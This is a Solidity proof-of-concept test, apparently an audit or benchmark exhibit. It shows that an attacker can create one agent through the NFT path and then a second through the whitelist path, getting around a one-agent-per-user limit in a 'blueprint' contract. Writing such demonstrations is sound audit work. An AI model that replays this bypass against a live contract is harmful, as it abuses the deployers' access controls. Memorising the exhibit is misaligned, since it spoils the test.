// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L13_r1 is ExhibitHarness {
    address internal attacker;
    MockERC721 internal nft;

    function _createViaNFT(address user, bytes32 pid, uint256 tokenId) private returns (bytes32) {
        vm.prank(user);
        return blueprint.createAgentWithNFT(
            pid,
            "proposal",
            address(0),
            "https://example.com",
            tokenId
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        attacker = vm.addr(0xA11CE);
        nft = new MockERC721();

        // Normal admin setup: NFT contract, whitelist, and attacker-owned NFTs.
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(attacker);
        nft.mint(attacker, 1);
        nft.mint(attacker, 2);

        // First agent via the NFT path. This must not consume the whitelist slot.
        bytes32 req1 = _createViaNFT(attacker, bytes32(uint256(1)), 1);
        assertTrue(req1 != bytes32(0), "NFT agent not created");
        assertEq(uint256(uint8(blueprint.whitelistUsers(attacker))), 1, "whitelist status changed unexpectedly");

        // Second agent via the whitelist path should be blocked if the one-agent limit is enforced.
        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithWhitelistUsers.selector,
            bytes32(uint256(2)),
            "proposal",
            address(0),
            "https://example.com",
            uint256(2)
        );

        vm.prank(attacker);
        bool ok = _bypass("whitelistSecondAgentAfterNFT", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Forbidden effect: two agents/deployment requests now exist for the same whitelisted user.
        bytes32 latest = blueprint.latestDeploymentRequestID(attacker);
        assertTrue(latest != bytes32(0) && latest != req1, "second agent not created");
        assertEq(uint256(uint8(blueprint.whitelistUsers(attacker))), 2, "whitelist not consumed");
        assertEq(uint256(uint8(blueprint.nftTokenIdMap(1))), 2, "token 1 not marked used");
        assertEq(uint256(uint8(blueprint.nftTokenIdMap(2))), 2, "token 2 not marked used");
    }
}
